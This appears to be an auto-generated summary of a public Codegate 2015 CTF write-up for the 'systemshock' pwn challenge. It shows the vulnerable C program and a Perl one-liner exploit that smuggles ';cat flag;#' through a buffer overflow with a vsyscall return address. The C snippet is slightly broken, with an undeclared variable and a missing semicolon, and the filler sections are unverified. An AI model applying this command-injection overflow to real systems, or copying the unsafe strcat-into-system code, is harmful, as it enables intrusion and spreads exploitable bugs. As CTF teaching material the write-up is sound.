# systemshock - Pwn 200 problem

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DF7A425C8A6B037D`
> Repository: pwning/public-writeup
> Original path: codegate2015/pwn200-systemshock/writeup.md
> Source: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2015/pwn200-systemshock/writeup.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Codegate 2015
**Difficulty:** 

## Description

Public codegate 2015 write-up for systemshock - Pwn 200 problem.

## Concept

Public codegate 2015 write-up for systemshock - Pwn 200 problem.

## Objective

Reproduce the documented solution for systemshock - Pwn 200 problem and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```c
int main(int argc, char **argv) {
  int i;
  char buf[256] = "id ";
  zero_environment();

  if (argv[1]) {
    strcat(dest, argv[1])
    for (i = 0; i < strlen(argv[1]) + 3; ++i) {
      if (!isalnum(dest[i]) && dest[i] != ' ') {
        return 1;
      }
    }
    return system(buf);
  }

  return 0;
}
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
./shock "$(perl -e '$x = ";cat flag;#";print $x,"A"x(0x128+0xe8-3-length($x)),pack("Q",0xffffffffff600404)')"
B9sdeage OVvn23oSx0ds9^^to NVxqjy is_extremely Hosx093t
Segmentation fault
```

## Source

- Repository: `pwning/public-writeup`
- Path: `codegate2015/pwn200-systemshock/writeup.md`
- Commit: `f335f8e27289ab8cc74a0bb76006b4c852e37af5`
- URL: https://github.com/pwning/public-writeup/blob/f335f8e27289ab8cc74a0bb76006b4c852e37af5/codegate2015/pwn200-systemshock/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
